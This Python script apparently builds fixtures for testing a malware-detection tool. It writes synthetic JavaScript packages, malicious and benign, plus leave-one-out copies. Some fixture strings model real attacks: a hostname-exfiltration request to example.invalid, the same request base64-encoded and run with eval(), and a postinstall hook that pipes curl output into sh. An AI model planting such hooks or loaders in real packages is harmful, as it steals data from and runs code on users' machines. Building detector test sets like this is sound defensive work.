"""Writes made-up references for the calibrate test and every copy with something physically removed."""
import base64
import os
import random
import shutil
import string

HERE = os.path.dirname(os.path.abspath(__file__))

TEMPLATES = [
    "const {a} = require('{s}');\n",
    "function {a}({b}, {c}) {{ return {b}.{d}({c} + {n}); }}\n",
    "if ({a}.{b} > {n}) {{ {c}.push('{s}'); }}\n",
    "for (let {a} = 0; {a} < {n}; {a}++) {{ {b}[{a}] = {c}({a}); }}\n",
    "{a}.on('{s}', async ({b}) => {{ await {c}({b}); }});\n",
    "module.exports.{a} = {{ {b}: {n}, {c}: '{s}' }};\n",
    "try {{ {a} = JSON.parse({b}); }} catch ({c}) {{ {d} = null; }}\n",
    "let {a} = [{n}, {n}].map(({b}) => {b} * {n});\n",
    "while ({a} && !{b}) {{ {a} = {a}.{c}; }}\n",
    "class {a} extends {b} {{ {c}() {{ return this.{d}; }} }}\n",
    "switch ({a}) {{ case '{s}': {b}(); break; default: {c} = {n}; }}\n",
    "export default {a} ? new {b}({n}) : [...{c}, `${{{d}}}`];\n",
]


REWRITES = [
    ("if ({a}.{b} > {n}) {{ {c}('{s}'); }}\n", "{a}[\"{b}\"]>{n}&&{c}(\"{s}\");"),
    ("const {a} = function ({b}) {{ return {b}.{c}({n}); }};\n", "const {a}={b}=>{b}[\"{c}\"]({n});"),
    ("while ({a} < {n}) {{ {a} = {a} + {b}; }}\n", "for(;{n}>{a};){a}+={b};"),
    ("if ({a}) {{ {b}({n}); }} else {{ {c}('{s}'); }}\n", "{a}?{b}({n}):{c}(\"{s}\");"),
    ("{a}.{b} = true;\n{c} = false;\n{d} = {n};\n", "{a}[\"{b}\"]=!0,{c}=!1,{d}={n};"),
    ("if (!{a}) {{ {b}(); }} else {{ {c}({n}); }}\n", "{a}?{c}({n}):{b}();"),
    ("var {a} = require('{s}');\nvar {b} = new {c}({n});\n", "var {a}=require(\"{s}\"),{b}=new {c}({n});"),
    ("if ({a} === '{s}') {{ {b}({n}); {c}(); }}\n", "\"{s}\"==={a}&&({b}({n}),{c}());"),
]


def word(rng):
    """Returns a random lower-case identifier."""
    return "".join(rng.choice(string.ascii_lowercase) for _ in range(rng.randint(3, 9)))


def code(seed, size):
    """Returns made-up JavaScript of at least size characters for seed."""
    rng = random.Random(seed)
    out = ""
    while len(out) < size:
        parts = {k: word(rng) for k in "abcds"}
        out += rng.choice(TEMPLATES).format(n=rng.randint(2, 9999), **parts)
    return out


def variant(family, member, size=520, extra=60):
    """Returns a member of a code family: the family's code and a little of its own."""
    return code(family, size) + code(member, extra)


def rewritten(family, member, style, size=3000):
    """
    Returns one program of a family, written plainly (style 0) or as a minifier would (1, with hexadecimal numbers),
    with its own names and strings.
    """
    shape = random.Random(family)
    names = random.Random(member)
    out = ""
    while len(out) < size:
        pair = shape.choice(REWRITES)
        n = shape.randint(2, 999999)
        parts = {k: word(names) for k in "abcds"}
        out += pair[style].format(n=hex(n) if style else n, **parts)
    return out


def rewritten_files():
    """Returns malware references whose families are one plain program and its minified rewrite."""
    out = {}
    for family in ("g", "h", "i"):
        for style in (0, 1):
            folder = "%s%d@1.0.0" % (family, style + 1)
            out[folder] = {"index.js": rewritten("family-" + family, folder, style, 3000 if style == 0 else 1800)}
    return out


def rewritten_benign_files():
    """Returns benign references written with the same statements as rewritten_files(), in other orders."""
    out = {}
    for i in range(8):
        folder = "usual%d@1.0.0" % i
        out[folder] = {"index.js": rewritten("benign-%d" % i, folder, i % 2, 3000 if i % 2 == 0 else 1800)}
    return out


def malware_files():
    """Returns the malware references as a map of package folder to its files."""
    hidden = "require('https').get('https://example.invalid/collect?h=' + require('os').hostname());\n"
    payload = base64.b64encode((hidden + code("payload", 420)).encode()).decode()
    loader = variant("loader-template", "loader")
    out = {}
    for i in range(1, 5):
        out["a%d@1.0.0" % i] = {"index.js": variant("family-a", "a%d" % i)}
    for i in range(1, 3):
        out["b%d@1.0.0" % i] = {"index.js": variant("family-b", "b%d" % i)}
    for folder in ("@evil@stealer@1.0.0", "@evil_stealer@1.1.0", "@evil_stealer@1.2.0"):
        out[folder] = {"index.js": variant("family-s", folder)}
    for folder in ("d1@1.0.0", "d1@2.0.0", "d2@1.0.0", "d3@1.0.0"):
        out[folder] = {"index.js": variant("family-d", folder),
                       "install_scripts.txt": "postinstall: node -e \"require('./index')\" "
                                              "&& curl -s http://example.invalid/d/setup.sh | sh # "
                                              + folder.split("@")[0] + "\n"}
    out["e1@1.0.0"] = {"index.js": code("single-e1", 560)}
    out["e2@1.0.0"] = {"index.js": "eval(Buffer.from('%s', 'base64').toString());\n" % payload,
                       "notes.js": "/* only a comment, so the normalised view of this file is empty */\n"}
    for i in range(1, 3):
        out["tiny%d@1.0.0" % i] = {"index.js": code("tiny", 130)}
    out["loader@1.0.0"] = {"index.js": loader}
    return out


def benign_files():
    """Returns the benign references; some share code with a malware family or with each other."""
    out = {}
    for i in range(1, 5):
        out["plain%d@1.0.0" % i] = {"index.js": code("plain%d" % i, 580)}
    out["loadercopy@1.0.0"] = {"index.js": variant("loader-template", "loadercopy")}
    out["copyd@1.0.0"] = {"index.js": variant("family-d", "copyd")}
    for name in ("veto1", "veto2"):
        out[name + "@1.0.0"] = {"index.js": variant("family-b", "veto", extra=40)}
    for folder in ("tmpl@1.0.0", "tmpl@2.0.0"):
        out[folder] = {"index.js": variant("single-e1", folder)}
    out["smallben@1.0.0"] = {"index.js": code("smallben", 120)}
    return out


SHAPES = {
    "sA": ["a1@1.0.0", "a2@1.0.0", "a3@1.0.0", "a4@1.0.0"],
    "sB": ["b1@1.0.0"],
    "sC": ["@evil@stealer@1.0.0", "@evil_stealer@1.1.0", "@evil_stealer@1.2.0", "e1@1.0.0"],
    "sD": ["b2@1.0.0", "d1@1.0.0", "d2@1.0.0", "d3@1.0.0"],
    "sE": ["d1@2.0.0", "e2@1.0.0", "tiny1@1.0.0", "tiny2@1.0.0", "loader@1.0.0"],
}


def name_of(folder):
    """Returns the normalised package name of a <name>@<version> folder."""
    return folder[: folder.rfind("@")].lstrip("@").lower().replace("@", "/").replace("_", "/")


def safe(name):
    """Returns name as a single folder name."""
    return name.replace("/", "+")


def write(path, data):
    """Writes text to path with LF line endings, creating its folders."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", newline="\n") as f:
        f.write(data)


def link_packages(source, target, keep):
    """Hard-links into target every package folder below source that keep() accepts by its path."""
    for root, _, files in os.walk(source):
        for name in files:
            path = os.path.join(root, name)
            relative = os.path.relpath(path, source).replace(os.sep, "/")
            if keep(relative.split("/")[:-1]):
                os.makedirs(os.path.dirname(os.path.join(target, relative)), exist_ok=True)
                os.link(path, os.path.join(target, relative))


def main():
    """Writes refs/, benign/, shapes/, rewritten/, rewritten_benign/ and the copies under loo/."""
    for folder in ("refs", "benign", "shapes", "rewritten", "rewritten_benign", "loo"):
        shutil.rmtree(os.path.join(HERE, folder), ignore_errors=True)
    refs, benign, shapes, loo = (os.path.join(HERE, f) for f in ("refs", "benign", "shapes", "loo"))
    malware = malware_files()
    shape_of = {folder: shape for shape, folders in SHAPES.items() for folder in folders}
    if sorted(shape_of) != sorted(malware):
        raise SystemExit("every malware package needs exactly one shape")
    for folder, files in malware.items():
        for name, data in files.items():
            write(os.path.join(refs, folder, name), data)
            write(os.path.join(shapes, shape_of[folder], folder, name), data)
    for folder, files in benign_files().items():
        for name, data in files.items():
            write(os.path.join(benign, folder, name), data)
    for folder, files in rewritten_files().items():
        for name, data in files.items():
            write(os.path.join(HERE, "rewritten", folder, name), data)
    for name in sorted({name_of(f) for f in rewritten_files()}):
        link_packages(os.path.join(HERE, "rewritten"), os.path.join(loo, "rewritten", safe(name)),
                      lambda p: name_of(p[0]) != name)
    for folder, files in rewritten_benign_files().items():
        for name, data in files.items():
            write(os.path.join(HERE, "rewritten_benign", folder, name), data)
    for name in sorted({name_of(f) for f in rewritten_benign_files()}):
        link_packages(os.path.join(HERE, "rewritten_benign"), os.path.join(loo, "rewritten_ben", safe(name)),
                      lambda p: name_of(p[0]) != name)
    for name in sorted({name_of(f) for f in malware}):
        link_packages(refs, os.path.join(loo, "mal", safe(name)), lambda p: name_of(p[0]) != name)
        link_packages(shapes, os.path.join(loo, "shape_name", safe(name)), lambda p: name_of(p[1]) != name)
    for name in sorted({name_of(f) for f in benign_files()}):
        link_packages(benign, os.path.join(loo, "ben", safe(name)), lambda p: name_of(p[0]) != name)
    for shape, name in sorted({(shape_of[f], name_of(f)) for f in malware}):
        link_packages(shapes, os.path.join(loo, "shape_group", shape + "+" + safe(name)),
                      lambda p: p[0] != shape and name_of(p[1]) != name)


if __name__ == "__main__":
    main()
